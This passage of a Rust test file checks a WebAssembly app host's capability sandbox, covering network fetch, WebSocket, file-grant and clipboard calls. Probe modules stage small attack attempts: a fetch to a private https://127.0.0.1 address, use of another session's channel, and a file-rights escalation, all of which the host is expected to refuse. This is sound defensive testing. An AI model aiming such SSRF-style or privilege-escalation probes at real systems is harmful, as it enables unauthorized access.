                assert_eq!(foreign, vec!["-5", "-5", "-5"]);

                // Trap cleanup
                let surf_b = host
                    .create_tab_surface(tab_b, Rect::new(0, 48, 4, 4).unwrap())
                    .unwrap();
                let mut slot_b = Some(i_b);
                assert_eq!(
                    host.step_tab_frame_isolated(s_b, &mut slot_b, surf_b, 7, 40, &[]),
                    Err(AbiError::ExecutionFailed)
                );
                assert!(slot_b.is_none());
                assert_eq!(host.audio_stats().unwrap().active_streams, 1);

                // Crash (SIGKILL) con datos pendientes en proceso hijo
                if use_process {
                    let pid_a = host.abi_child_pid(s_a, i_a).unwrap().unwrap();
                    assert!(
                        Command::new("kill")
                            .args(["-KILL", &pid_a.to_string()])
                            .status()
                            .unwrap()
                            .success()
                    );
                    assert_eq!(
                        host.step_abi_app(s_a, i_a, 3, 50, vec![]),
                        Err(AbiError::ExecutionFailed)
                    );
                    wait_no_pid(pid_a);
                    assert_eq!(host.audio_stats().unwrap().active_streams, 0);
                    assert_eq!(host.audio_stats().unwrap().buffered_bytes, 0);
                }

                host.shutdown();
                assert!(live_children().is_empty());
            }
        });
    }
}

#[cfg(all(feature = "net", feature = "nav"))]
mod br03_fetch {
    use super::*;
    use std::net::IpAddr;
    use std::sync::{Arc, Condvar, Mutex, atomic::AtomicBool};
    use wasos_protocol::{FetchDnsResolver, FetchError, FetchLimits, FetchRequest, FetchTransport};

    struct FixedDns(Vec<IpAddr>);
    impl FetchDnsResolver for FixedDns {
        fn resolve(&self, _host: &str) -> Result<Vec<IpAddr>, FetchError> {
            Ok(self.0.clone())
        }
    }

    struct ControlledFetchTransport {
        released: Mutex<bool>,
        cv: Condvar,
        body: Vec<u8>,
    }

    impl ControlledFetchTransport {
        fn new(start_released: bool, body: Vec<u8>) -> Self {
            Self {
                released: Mutex::new(start_released),
                cv: Condvar::new(),
                body,
            }
        }
        fn release(&self) {
            let mut g = self.released.lock().unwrap();
            *g = true;
            self.cv.notify_all();
        }
    }

    impl FetchTransport for ControlledFetchTransport {
        fn send_fetch(
            &self,
            _resolved: std::net::SocketAddr,
            _req: &FetchRequest,
            _limits: FetchLimits,
            cancelled: &AtomicBool,
        ) -> Result<(u16, Option<String>, Vec<u8>), FetchError> {
            let mut g = self.released.lock().unwrap();
            while !*g {
                if cancelled.load(std::sync::atomic::Ordering::Acquire) {
                    return Err(FetchError::Cancelled);
                }
                let (ng, _) = self.cv.wait_timeout(g, Duration::from_millis(5)).unwrap();
                g = ng;
            }
            if cancelled.load(std::sync::atomic::Ordering::Acquire) {
                return Err(FetchError::Cancelled);
            }
            Ok((200, Some("text/plain".to_owned()), self.body.clone()))
        }
    }

    fn fetch_probe_wasm() -> Vec<u8> {
        wat::parse_str(
            r#"(module
                (import "wasos_v0" "fetch_start" (func $start (param i32 i32 i32 i32 i32) (result i64)))
                (import "wasos_v0" "fetch_poll" (func $poll (param i64 i32 i32) (result i32)))
                (import "wasos_v0" "fetch_cancel" (func $cancel (param i64) (result i32)))
                (import "wasos_v0" "log" (func $log (param i32 i32) (result i32)))

                (memory (export "memory") 1)
                (data (i32.const 1024) "https://api.example/data")
                (data (i32.const 1100) "https://127.0.0.1/secret")
                (global $req (mut i64) (i64.const 0))

                (func $log_i64 (param $v i64)
                    (local $neg i32)
                    (local $n i64)
                    (local $pos i32)
                    (local.set $pos (i32.const 4096))
                    (if (i64.lt_s (local.get $v) (i64.const 0))
                        (then
                            (local.set $neg (i32.const 1))
                            (local.set $n (i64.sub (i64.const 0) (local.get $v)))
                        )
                        (else (local.set $n (local.get $v)))
                    )
                    (if (i64.eqz (local.get $n))
                        (then
                            (local.set $pos (i32.sub (local.get $pos) (i32.const 1)))
                            (i32.store8 (local.get $pos) (i32.const 48))
                        )
                        (else
                            (block $done
                                (loop $lp
                                    (br_if $done (i64.eqz (local.get $n)))
                                    (local.set $pos (i32.sub (local.get $pos) (i32.const 1)))
                                    (i32.store8 (local.get $pos) (i32.add (i32.const 48) (i32.wrap_i64 (i64.rem_u (local.get $n) (i64.const 10)))))
                                    (local.set $n (i64.div_u (local.get $n) (i64.const 10)))
                                    (br $lp)
                                )
                            )
                        )
                    )
                    (if (local.get $neg)
                        (then
                            (local.set $pos (i32.sub (local.get $pos) (i32.const 1)))
                            (i32.store8 (local.get $pos) (i32.const 45))
                        )
                    )
                    (drop (call $log (local.get $pos) (i32.sub (i32.const 4096) (local.get $pos))))
                )

                (func (export "wasos_init") (param i32 i32))

                (func (export "wasos_frame") (param $dt i32)
                    (local $r i64)
                    (local $n i32)
                    ;; dt=1: GET https://api.example/data
                    (if (i32.eq (local.get $dt) (i32.const 1))
                        (then
                            (local.set $r (call $start (i32.const 1) (i32.const 1024) (i32.const 24) (i32.const 0) (i32.const 0)))
                            (global.set $req (local.get $r))
                            (call $log_i64 (local.get $r))
                        )
                    )
                    ;; dt=2: poll
                    (if (i32.eq (local.get $dt) (i32.const 2))
                        (then
                            (local.set $n (call $poll (global.get $req) (i32.const 2048) (i32.const 256)))
                            (call $log_i64 (i64.extend_i32_s (local.get $n)))
                        )
                    )
                    ;; dt=3: cancel
                    (if (i32.eq (local.get $dt) (i32.const 3))
                        (then
                            (call $log_i64 (i64.extend_i32_s (call $cancel (global.get $req))))
                        )
                    )
                    ;; dt=4: GET private https://127.0.0.1/secret
                    (if (i32.eq (local.get $dt) (i32.const 4))
                        (then
                            (call $log_i64 (call $start (i32.const 1) (i32.const 1100) (i32.const 24) (i32.const 0) (i32.const 0)))
                        )
                    )
                )
            )"#,
        )
        .unwrap()
    }

    fn run_fetch_granted(use_process: bool) -> (String, String, String, String) {
        let host = wasos_app::boot().unwrap();
        if use_process {
            assert!(host.remove_abi());
            host.install_abi_process().unwrap();
        }
        host.set_net_fetch_dns_resolver(Arc::new(FixedDns(vec!["93.184.216.34".parse().unwrap()])))
            .unwrap();
        let tr = Arc::new(ControlledFetchTransport::new(
            false,
            b"hello-fetch".to_vec(),
        ));
        host.set_net_fetch_transport(tr.clone()).unwrap();

        let origin = VerifiedOrigin::https("app.example", None).unwrap();
        let tab = host.open_tab(origin.clone()).unwrap();
        let s = host.tab_session(tab).unwrap();
        host.host_navigate(s, origin, AppRoute::parse("/").unwrap())
            .unwrap();
        host.allow_net_destination(s, "api.example", 443).unwrap();

        let inst = host.spawn_abi_app(s, &fetch_probe_wasm(), 4, 4).unwrap();
        let r1 = host.step_abi_app(s, inst, 1, 10, vec![]).unwrap().logs[0].clone();
        assert!(r1.parse::<i64>().unwrap() > 0);
        tr.release();
        let deadline = Instant::now() + Duration::from_secs(2);
        let mut r2 = "0".to_owned();
        while Instant::now() < deadline {
            r2 = host.step_abi_app(s, inst, 2, 20, vec![]).unwrap().logs[0].clone();
            if r2 != "0" {
                break;
            }
            thread::sleep(Duration::from_millis(5));
        }
        assert!(r2.parse::<i32>().unwrap() > 0);

        // Cancelación explícita
        let _ = host.step_abi_app(s, inst, 1, 30, vec![]).unwrap();
        let r3 = host.step_abi_app(s, inst, 3, 40, vec![]).unwrap().logs[0].clone();

        // Sin proveedor net -> Unavailable (-6)
        assert!(host.remove_net());
        let r4 = host.step_abi_app(s, inst, 1, 50, vec![]).unwrap().logs[0].clone();
        assert_eq!(r4, "-6");

        host.shutdown();
        assert!(live_children().is_empty());
        (r1, r2, r3, r4)
    }

    #[test]
    fn child_fetch_granted() {
        supervised("br03_fetch::child_fetch_granted", || {
            let local = run_fetch_granted(false);
            let child = run_fetch_granted(true);
            assert_eq!(child, local, "paridad local (15) vs hijo (20) en fetch");
        });
    }

    #[test]
    fn child_fetch_destination_attack() {
        supervised("br03_fetch::child_fetch_destination_attack", || {
            let wasm = fetch_probe_wasm();
            for use_process in [false, true] {
                let host = wasos_app::boot().unwrap();
                if use_process {
                    assert!(host.remove_abi());
                    host.install_abi_process().unwrap();
                }
                host.set_net_fetch_dns_resolver(Arc::new(FixedDns(vec![
                    "93.184.216.34".parse().unwrap(),
                ])))
                .unwrap();
                let tr = Arc::new(ControlledFetchTransport::new(false, b"late".to_vec()));
                host.set_net_fetch_transport(tr.clone()).unwrap();

                let origin = VerifiedOrigin::https("app.example", None).unwrap();
                let tab = host.open_tab(origin.clone()).unwrap();
                let s = host.tab_session(tab).unwrap();
                host.host_navigate(s, origin.clone(), AppRoute::parse("/").unwrap())
                    .unwrap();
                let inst = host.spawn_abi_app(s, &wasm, 4, 4).unwrap();

                // Sin concesión y destino privado -> -5
                assert_eq!(
                    host.step_abi_app(s, inst, 1, 10, vec![]).unwrap().logs,
                    vec!["-5"]
                );
                assert_eq!(
                    host.step_abi_app(s, inst, 4, 20, vec![]).unwrap().logs,
                    vec!["-5"]
                );

                // Concesión y cancelación al navegar
                host.allow_net_destination(s, "api.example", 443).unwrap();
                let r_start = host.step_abi_app(s, inst, 1, 30, vec![]).unwrap().logs;
                assert!(r_start[0].parse::<i64>().unwrap() > 0);
                assert_eq!(host.fetch_stats().unwrap().inflight_requests, 1);
                host.host_navigate(s, origin.clone(), AppRoute::parse("/next").unwrap())
                    .unwrap();
                let r_late = host.step_abi_app(s, inst, 2, 40, vec![]).unwrap().logs;
                assert!(r_late[0] == "-7" || r_late[0] == "-8", "late={r_late:?}");
                assert_eq!(host.fetch_stats().unwrap().inflight_requests, 0);

                // Concesión revocada -> -5
                assert_eq!(host.revoke_net_destination(s, "api.example", 443), Ok(true));
                assert_eq!(
                    host.step_abi_app(s, inst, 1, 50, vec![]).unwrap().logs,
                    vec!["-5"]
                );

                // Caída SIGKILL con fetch en vuelo libera cuota
                if use_process {
                    host.allow_net_destination(s, "api.example", 443).unwrap();
                    let _ = host.step_abi_app(s, inst, 1, 60, vec![]).unwrap();
                    assert_eq!(host.fetch_stats().unwrap().inflight_requests, 1);
                    let pid = host.abi_child_pid(s, inst).unwrap().unwrap();
                    assert!(
                        Command::new("kill")
                            .args(["-KILL", &pid.to_string()])
                            .status()
                            .unwrap()
                            .success()
                    );
                    assert_eq!(
                        host.step_abi_app(s, inst, 2, 70, vec![]),
                        Err(AbiError::ExecutionFailed)
                    );
                    wait_no_pid(pid);
                    assert_eq!(host.fetch_stats().unwrap().inflight_requests, 0);
                }

                tr.release();
                host.shutdown();
                assert!(live_children().is_empty());
            }
        });
    }
}

#[cfg(all(feature = "net", feature = "nav"))]
mod br04_ws {
    use super::*;
    use std::collections::VecDeque;
    use std::net::{IpAddr, SocketAddr};
    use std::sync::{Arc, Mutex, atomic::AtomicBool};
    use wasos_protocol::{
        FetchDnsResolver, FetchError, WsConnection, WsError, WsLimits, WsMessage, WsTransport,
        WsUrl,
    };

    struct FixedWsDns(Vec<IpAddr>);
    impl FetchDnsResolver for FixedWsDns {
        fn resolve(&self, _host: &str) -> Result<Vec<IpAddr>, FetchError> {
            Ok(self.0.clone())
        }
    }

    struct EchoWsConn {
        queue: Mutex<VecDeque<WsMessage>>,
        hold_tx: Arc<AtomicBool>,
    }
    impl WsConnection for EchoWsConn {
        fn send_message(&mut self, msg: &WsMessage) -> Result<(), WsError> {
            while self.hold_tx.load(std::sync::atomic::Ordering::Acquire) {
                thread::sleep(Duration::from_millis(2));
            }
            self.queue.lock().unwrap().push_back(msg.clone());
            Ok(())
        }
        fn recv_message(&mut self, _max_bytes: usize) -> Result<Option<WsMessage>, WsError> {
            Ok(self.queue.lock().unwrap().pop_front())
        }
        fn close(&mut self) {}
    }

    struct EchoWsTransport {
        hold_tx: Arc<AtomicBool>,
    }
    impl EchoWsTransport {
        fn new(hold_tx: bool) -> Self {
            Self {
                hold_tx: Arc::new(AtomicBool::new(hold_tx)),
            }
        }
    }
    impl WsTransport for EchoWsTransport {
        fn connect(
            &self,
            _resolved: SocketAddr,
            _url: &WsUrl,
            _limits: WsLimits,
            _cancelled: &AtomicBool,
        ) -> Result<Box<dyn WsConnection>, WsError> {
            Ok(Box::new(EchoWsConn {
                queue: Mutex::new(VecDeque::new()),
                hold_tx: self.hold_tx.clone(),
            }))
        }
    }

    fn ws_probe_wasm() -> Vec<u8> {
        wat::parse_str(
            r#"(module
                (import "wasos_v0" "ws_open" (func $open (param i32 i32) (result i64)))
                (import "wasos_v0" "ws_send" (func $send (param i64 i32 i32 i32) (result i32)))
                (import "wasos_v0" "ws_recv" (func $recv (param i64 i32 i32) (result i32)))
                (import "wasos_v0" "ws_close" (func $close (param i64) (result i32)))
                (import "wasos_v0" "log" (func $log (param i32 i32) (result i32)))

                (memory (export "memory") 1)
                (data (i32.const 1024) "wss://ws.example/echo")
                (data (i32.const 1100) "hola")
                (global $ch (mut i64) (i64.const 0))

                (func $log_i64 (param $v i64)
                    (local $neg i32)
                    (local $n i64)
                    (local $pos i32)
                    (local.set $pos (i32.const 4096))
                    (if (i64.lt_s (local.get $v) (i64.const 0))
                        (then
                            (local.set $neg (i32.const 1))
                            (local.set $n (i64.sub (i64.const 0) (local.get $v)))
                        )
                        (else (local.set $n (local.get $v)))
                    )
                    (if (i64.eqz (local.get $n))
                        (then
                            (local.set $pos (i32.sub (local.get $pos) (i32.const 1)))
                            (i32.store8 (local.get $pos) (i32.const 48))
                        )
                        (else
                            (block $done
                                (loop $lp
                                    (br_if $done (i64.eqz (local.get $n)))
                                    (local.set $pos (i32.sub (local.get $pos) (i32.const 1)))
                                    (i32.store8 (local.get $pos) (i32.add (i32.const 48) (i32.wrap_i64 (i64.rem_u (local.get $n) (i64.const 10)))))
                                    (local.set $n (i64.div_u (local.get $n) (i64.const 10)))
                                    (br $lp)
                                )
                            )
                        )
                    )
                    (if (local.get $neg)
                        (then
                            (local.set $pos (i32.sub (local.get $pos) (i32.const 1)))
                            (i32.store8 (local.get $pos) (i32.const 45))
                        )
                    )
                    (drop (call $log (local.get $pos) (i32.sub (i32.const 4096) (local.get $pos))))
                )

                (func (export "wasos_init") (param i32 i32))

                (func (export "wasos_frame") (param $dt i32)
                    (local $c i64)
                    ;; dt=1: open
                    (if (i32.eq (local.get $dt) (i32.const 1))
                        (then
                            (local.set $c (call $open (i32.const 1024) (i32.const 21)))
                            (global.set $ch (local.get $c))
                            (call $log_i64 (local.get $c))
                        )
                    )
                    ;; dt=2: send text "hola"
                    (if (i32.eq (local.get $dt) (i32.const 2))
                        (then
                            (call $log_i64 (i64.extend_i32_s (call $send (global.get $ch) (i32.const 1) (i32.const 1100) (i32.const 4))))
                        )
                    )
                    ;; dt=3: recv
                    (if (i32.eq (local.get $dt) (i32.const 3))
                        (then
                            (call $log_i64 (i64.extend_i32_s (call $recv (global.get $ch) (i32.const 2048) (i32.const 256))))
                        )
                    )
                    ;; dt=4: close
                    (if (i32.eq (local.get $dt) (i32.const 4))
                        (then
                            (call $log_i64 (i64.extend_i32_s (call $close (global.get $ch))))
                        )
                    )
                    ;; dt=5: send to foreign channel 1
                    (if (i32.eq (local.get $dt) (i32.const 5))
                        (then
                            (call $log_i64 (i64.extend_i32_s (call $send (i64.const 1) (i32.const 1) (i32.const 1100) (i32.const 4))))
                            (call $log_i64 (i64.extend_i32_s (call $close (i64.const 1))))
                        )
                    )
                    ;; dt=6: saturate TX queue (3 sends with max_tx_queue_messages=1)
                    (if (i32.eq (local.get $dt) (i32.const 6))
                        (then
                            (call $log_i64 (i64.extend_i32_s (call $send (global.get $ch) (i32.const 1) (i32.const 1100) (i32.const 4))))
                            (call $log_i64 (i64.extend_i32_s (call $send (global.get $ch) (i32.const 1) (i32.const 1100) (i32.const 4))))
                            (call $log_i64 (i64.extend_i32_s (call $send (global.get $ch) (i32.const 1) (i32.const 1100) (i32.const 4))))
                        )
                    )
                )
            )"#,
        )
        .unwrap()
    }

    fn run_ws_echo(
        use_process: bool,
    ) -> (
        Vec<String>,
        Vec<String>,
        Vec<String>,
        Vec<String>,
        Vec<String>,
    ) {
        let host = wasos_app::boot().unwrap();
        if use_process {
            assert!(host.remove_abi());
            host.install_abi_process().unwrap();
        }
        host.set_net_ws_dns_resolver(Arc::new(FixedWsDns(vec!["93.184.216.34".parse().unwrap()])))
            .unwrap();
        host.set_net_ws_transport(Arc::new(EchoWsTransport::new(false)))
            .unwrap();

        let origin = VerifiedOrigin::https("app.example", None).unwrap();
        let tab = host.open_tab(origin.clone()).unwrap();
        let s = host.tab_session(tab).unwrap();
        host.host_navigate(s, origin, AppRoute::parse("/").unwrap())
            .unwrap();
        host.allow_net_destination(s, "ws.example", 443).unwrap();

        let inst = host.spawn_abi_app(s, &ws_probe_wasm(), 4, 4).unwrap();
        let r1 = host.step_abi_app(s, inst, 1, 10, vec![]).unwrap().logs;
        let r2 = host.step_abi_app(s, inst, 2, 20, vec![]).unwrap().logs;
        let deadline = Instant::now() + Duration::from_secs(2);
        let mut r3 = vec!["0".to_owned()];
        while Instant::now() < deadline {
            r3 = host.step_abi_app(s, inst, 3, 30, vec![]).unwrap().logs;
            if r3[0] != "0" {
                break;
            }
            thread::sleep(Duration::from_millis(5));
        }
        assert_eq!(r3, vec!["5"]); // 1 byte kind + 4 bytes "hola"
        let r4 = host.step_abi_app(s, inst, 4, 40, vec![]).unwrap().logs;
        assert_eq!(r4, vec!["1"]);
        assert_eq!(host.ws_stats().unwrap().active_channels, 0);

        assert!(host.remove_net());
        let r5 = host.step_abi_app(s, inst, 1, 50, vec![]).unwrap().logs;
        assert_eq!(r5, vec!["-6"]);

        host.shutdown();
        assert!(live_children().is_empty());
        (r1, r2, r3, r4, r5)
    }

    #[test]
    fn child_ws_echo_close() {
        supervised("br04_ws::child_ws_echo_close", || {
            let local = run_ws_echo(false);
            let child = run_ws_echo(true);
            assert_eq!(child, local, "paridad local (15) vs hijo (20) en ws");
        });
    }

    #[test]
    fn child_ws_queue_attack() {
        supervised("br04_ws::child_ws_queue_attack", || {
            let wasm = ws_probe_wasm();
            for use_process in [false, true] {
                let host = wasos_app::boot().unwrap();
                if use_process {
                    assert!(host.remove_abi());
                    host.install_abi_process().unwrap();
                }
                host.set_net_ws_dns_resolver(Arc::new(FixedWsDns(vec![
                    "93.184.216.34".parse().unwrap(),
                ])))
                .unwrap();
                let ws_tr = Arc::new(EchoWsTransport::new(true));
                host.set_net_ws_transport(ws_tr.clone()).unwrap();
                host.set_net_ws_limits(
                    WsLimits::new(1024, 64, 4, 16, 1, 64, 1, 64, 5_000).unwrap(),
                )
                .unwrap();

                let origin = VerifiedOrigin::https("app.example", None).unwrap();
                let tab_a = host.open_tab(origin.clone()).unwrap();
                let s_a = host.tab_session(tab_a).unwrap();
                host.host_navigate(s_a, origin.clone(), AppRoute::parse("/").unwrap())
                    .unwrap();
                host.allow_net_destination(s_a, "ws.example", 443).unwrap();
                let i_a = host.spawn_abi_app(s_a, &wasm, 4, 4).unwrap();

                let tab_b = host.open_tab(origin.clone()).unwrap();
                let s_b = host.tab_session(tab_b).unwrap();
                host.host_navigate(s_b, origin.clone(), AppRoute::parse("/b").unwrap())
                    .unwrap();
                host.allow_net_destination(s_b, "ws.example", 443).unwrap();
                let i_b = host.spawn_abi_app(s_b, &wasm, 4, 4).unwrap();

                assert!(
                    host.step_abi_app(s_a, i_a, 1, 10, vec![]).unwrap().logs[0]
                        .parse::<i64>()
                        .unwrap()
                        > 0
                );
                let foreign = host.step_abi_app(s_b, i_b, 5, 20, vec![]).unwrap().logs;
                assert_eq!(foreign, vec!["-5", "-5"]);
                let q = host.step_abi_app(s_a, i_a, 6, 30, vec![]).unwrap().logs;
                ws_tr
                    .hold_tx
                    .store(false, std::sync::atomic::Ordering::Release);
                assert!(
                    q.iter().any(|x| x == "-11"),
                    "se esperaba QueueFull (-11): {q:?}"
                );

                // Liberación al navegar
                host.host_navigate(s_a, origin.clone(), AppRoute::parse("/next").unwrap())
                    .unwrap();
                assert_eq!(host.ws_stats().unwrap().active_channels, 0);

                // Liberación tras SIGKILL en hijo
                if use_process {
                    assert!(
                        host.step_abi_app(s_b, i_b, 1, 40, vec![]).unwrap().logs[0]
                            .parse::<i64>()
                            .unwrap()
                            > 0
                    );
                    assert_eq!(host.ws_stats().unwrap().active_channels, 1);
                    let pid_b = host.abi_child_pid(s_b, i_b).unwrap().unwrap();
                    assert!(
                        Command::new("kill")
                            .args(["-KILL", &pid_b.to_string()])
                            .status()
                            .unwrap()
                            .success()
                    );
                    assert_eq!(
                        host.step_abi_app(s_b, i_b, 3, 50, vec![]),
                        Err(AbiError::ExecutionFailed)
                    );
                    wait_no_pid(pid_b);
                    assert_eq!(host.ws_stats().unwrap().active_channels, 0);
                }

                host.shutdown();
                assert!(live_children().is_empty());
            }
        });
    }
}

#[cfg(all(feature = "fs", feature = "nav"))]
mod br05_fs {
    use super::*;
    use wasos_protocol::FileRights;

    fn fs_probe_wasm() -> Vec<u8> {
        wat::parse_str(
            r#"(module
                (import "wasos_v0" "input_poll" (func $poll (param i32) (result i32)))
                (import "wasos_v0" "fs_pick_open" (func $open (param i32) (result i64)))
                (import "wasos_v0" "fs_read" (func $read (param i64 i64 i32 i32) (result i32)))
                (import "wasos_v0" "fs_write" (func $write (param i64 i32 i32) (result i32)))
                (import "wasos_v0" "fs_close" (func $close (param i64) (result i32)))
                (import "wasos_v0" "log" (func $log (param i32 i32) (result i32)))

                (memory (export "memory") 1)
                (data (i32.const 1024) "nuevo")
                (global $tok (mut i64) (i64.const 0))

                (func $log_i64 (param $v i64)
                    (local $neg i32)
                    (local $n i64)
                    (local $pos i32)
                    (local.set $pos (i32.const 4096))
                    (if (i64.lt_s (local.get $v) (i64.const 0))
                        (then
                            (local.set $neg (i32.const 1))
                            (local.set $n (i64.sub (i64.const 0) (local.get $v)))
                        )
                        (else (local.set $n (local.get $v)))
                    )
                    (if (i64.eqz (local.get $n))
                        (then
                            (local.set $pos (i32.sub (local.get $pos) (i32.const 1)))
                            (i32.store8 (local.get $pos) (i32.const 48))
                        )
                        (else
                            (block $done
                                (loop $lp
                                    (br_if $done (i64.eqz (local.get $n)))
                                    (local.set $pos (i32.sub (local.get $pos) (i32.const 1)))
                                    (i32.store8 (local.get $pos) (i32.add (i32.const 48) (i32.wrap_i64 (i64.rem_u (local.get $n) (i64.const 10)))))
                                    (local.set $n (i64.div_u (local.get $n) (i64.const 10)))
                                    (br $lp)
                                )
                            )
                        )
                    )
                    (if (local.get $neg)
                        (then
                            (local.set $pos (i32.sub (local.get $pos) (i32.const 1)))
                            (i32.store8 (local.get $pos) (i32.const 45))
                        )
                    )
                    (drop (call $log (local.get $pos) (i32.sub (i32.const 4096) (local.get $pos))))
                )

                (func (export "wasos_init") (param i32 i32))

                (func (export "wasos_frame") (param $dt i32)
                    (local $t i64)
                    (loop $drain
                        (if (i32.eq (call $poll (i32.const 0)) (i32.const 1))
                            (then br $drain)
                        )
                    )
                    ;; dt=1: pick Read + read [0..64)
                    (if (i32.eq (local.get $dt) (i32.const 1))
                        (then
                            (local.set $t (call $open (i32.const 0)))
                            (global.set $tok (local.get $t))
                            (call $log_i64 (local.get $t))
                            (if (i64.gt_s (local.get $t) (i64.const 0))
                                (then
                                    (call $log_i64 (i64.extend_i32_s (call $read (local.get $t) (i64.const 0) (i32.const 2048) (i32.const 64))))
                                )
                            )
                        )
                    )
                    ;; dt=2: intentar escribir sobre handle Read + cerrar + reutilizar token
                    (if (i32.eq (local.get $dt) (i32.const 2))
                        (then
                            (call $log_i64 (i64.extend_i32_s (call $write (global.get $tok) (i32.const 1024) (i32.const 5))))
                            (call $log_i64 (i64.extend_i32_s (call $close (global.get $tok))))
                            (call $log_i64 (i64.extend_i32_s (call $read (global.get $tok) (i64.const 0) (i32.const 2048) (i32.const 64))))
                        )
                    )
                    ;; dt=3: pick Read sin cerrar (para probar SIGKILL)
                    (if (i32.eq (local.get $dt) (i32.const 3))
                        (then
                            (call $log_i64 (call $open (i32.const 0)))
                        )
                    )
                    ;; dt=4: intentar ampliar derechos pidiendo Write sobre concesión Read
                    (if (i32.eq (local.get $dt) (i32.const 4))
                        (then
                            (call $log_i64 (call $open (i32.const 1)))
                        )
                    )
                )
            )"#,
        )
        .unwrap()
    }

    fn run_grant_cycle(use_process: bool) -> (Vec<String>, Vec<String>, Vec<String>) {
        let dir = std::env::temp_dir().join(format!(
            "wasos-br05-{}-{}",
            std::process::id(),
            u8::from(use_process)
        ));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).unwrap();
        fs::write(dir.join("nota.txt"), b"hola-fs").unwrap();

        let host = wasos_app::boot().unwrap();
        if use_process {
            assert!(host.remove_abi());
            host.install_abi_process().unwrap();
        }
        let origin = VerifiedOrigin::https("fs.example", None).unwrap();
        let tab = host.open_tab(origin.clone()).unwrap();
        let s = host.tab_session(tab).unwrap();
        let surf = host
            .create_tab_surface(tab, Rect::new(0, 48, 4, 4).unwrap())
            .unwrap();
        host.activate_tab(tab).unwrap();
        host.host_navigate(s, origin, AppRoute::parse("/").unwrap())
            .unwrap();
        host.queue_picked_file(s, &dir, "nota.txt", FileRights::Read)
            .unwrap();

        let inst = host.spawn_abi_app(s, &fs_probe_wasm(), 4, 4).unwrap();
        let click = vec![AbiEvent {
            kind: AbiEventKind::MouseDown,
            a: 1,
            b: 1,
            c: 0,
        }];
        let r1 = host
            .step_interactive_session_with_events(s, inst, surf, 1, 10, &click)
            .unwrap()
            .logs;
        assert_eq!(r1, vec!["1", "7"]);
        assert_eq!(host.fs_stats().unwrap().active_grants, 1);

        let r2 = host
            .step_interactive_session_with_events(s, inst, surf, 2, 20, &[])
            .unwrap()
            .logs;
        assert_eq!(r2, vec!["-5", "0", "-7"]);
        assert_eq!(host.fs_stats().unwrap().active_grants, 0);

        assert!(host.remove_fs());
        let r3 = host
            .step_interactive_session_with_events(s, inst, surf, 3, 30, &click)
            .unwrap()
            .logs;
        assert_eq!(r3, vec!["-6"]);

        host.shutdown();
        let _ = fs::remove_dir_all(&dir);
        assert!(live_children().is_empty());
        (r1, r2, r3)
    }

    #[test]
    fn child_file_grant_cycle() {
        supervised("br05_fs::child_file_grant_cycle", || {
            let local = run_grant_cycle(false);
            let child = run_grant_cycle(true);
            assert_eq!(child, local, "paridad local (15) vs hijo (20) en fs");
        });
    }

    #[test]
    fn child_file_rights_attack() {
        supervised("br05_fs::child_file_rights_attack", || {
            let dir = std::env::temp_dir().join(format!("wasos-br05-atk-{}", std::process::id()));
            let _ = fs::remove_dir_all(&dir);
            fs::create_dir_all(&dir).unwrap();
            fs::write(dir.join("ro.txt"), b"secreto").unwrap();
            let wasm = fs_probe_wasm();
            let click = vec![AbiEvent {
                kind: AbiEventKind::MouseDown,
                a: 1,
                b: 1,
                c: 0,
            }];

            for use_process in [false, true] {
                let host = wasos_app::boot().unwrap();
                if use_process {
                    assert!(host.remove_abi());
                    host.install_abi_process().unwrap();
                }
                let origin = VerifiedOrigin::https("fs.example", None).unwrap();
                let tab = host.open_tab(origin.clone()).unwrap();
                let s = host.tab_session(tab).unwrap();
                let surf = host
                    .create_tab_surface(tab, Rect::new(0, 48, 4, 4).unwrap())
                    .unwrap();
                host.activate_tab(tab).unwrap();
                host.host_navigate(s, origin, AppRoute::parse("/").unwrap())
                    .unwrap();
                let inst = host.spawn_abi_app(s, &wasm, 4, 4).unwrap();

                // Ampliación de derechos: Read pre-encolado, app pide Write -> -5
                host.queue_picked_file(s, &dir, "ro.txt", FileRights::Read)
                    .unwrap();
                let r_esc = host
                    .step_interactive_session_with_events(s, inst, surf, 4, 10, &click)
                    .unwrap()
                    .logs;
                assert_eq!(r_esc, vec!["-5"]);
                assert_eq!(host.fs_stats().unwrap().active_grants, 0);

                // SIGKILL con FileHandle vivo revoca concesión
                if use_process {
                    host.queue_picked_file(s, &dir, "ro.txt", FileRights::Read)
                        .unwrap();
                    let r_open = host
                        .step_interactive_session_with_events(s, inst, surf, 3, 20, &click)
                        .unwrap()
                        .logs;
                    assert_eq!(r_open, vec!["1"]);
                    assert_eq!(host.fs_stats().unwrap().active_grants, 1);
                    let pid = host.abi_child_pid(s, inst).unwrap().unwrap();
                    assert!(
                        Command::new("kill")
                            .args(["-KILL", &pid.to_string()])
                            .status()
                            .unwrap()
                            .success()
                    );
                    assert_eq!(
                        host.step_abi_app(s, inst, 2, 30, vec![]),
                        Err(AbiError::ExecutionFailed)
                    );
                    wait_no_pid(pid);
                    assert_eq!(host.fs_stats().unwrap().active_grants, 0);
                }

                host.shutdown();
                assert!(live_children().is_empty());
            }
            let _ = fs::remove_dir_all(&dir);
        });
    }
}

mod br06_clipboard {
    use super::*;

    fn clipboard_probe_wasm() -> Vec<u8> {
        wat::parse_str(
            r#"(module
                (import "wasos_v0" "input_poll" (func $poll (param i32) (result i32)))
                (import "wasos_v0" "clipboard_read" (func $read (param i32 i32) (result i32)))
                (import "wasos_v0" "clipboard_write" (func $write (param i32 i32) (result i32)))
                (import "wasos_v0" "log" (func $log (param i32 i32) (result i32)))

                (memory (export "memory") 1)
                (data (i32.const 1024) "copiado")
                (data (i32.const 1040) "\ff\fe")

                (func $log_i32 (param $v i32)
                    (local $neg i32)
                    (local $n i32)
                    (local $pos i32)
                    (local.set $pos (i32.const 4096))
                    (if (i32.lt_s (local.get $v) (i32.const 0))
                        (then
                            (local.set $neg (i32.const 1))
                            (local.set $n (i32.sub (i32.const 0) (local.get $v)))
                        )
                        (else (local.set $n (local.get $v)))
                    )
                    (if (i32.eqz (local.get $n))
                        (then
                            (local.set $pos (i32.sub (local.get $pos) (i32.const 1)))
                            (i32.store8 (local.get $pos) (i32.const 48))
                        )
                        (else
                            (block $done
                                (loop $lp
                                    (br_if $done (i32.eqz (local.get $n)))
                                    (local.set $pos (i32.sub (local.get $pos) (i32.const 1)))
                                    (i32.store8 (local.get $pos) (i32.add (i32.const 48) (i32.rem_u (local.get $n) (i32.const 10))))
                                    (local.set $n (i32.div_u (local.get $n) (i32.const 10)))
                                    (br $lp)
                                )
                            )
                        )
                    )
                    (if (local.get $neg)
                        (then
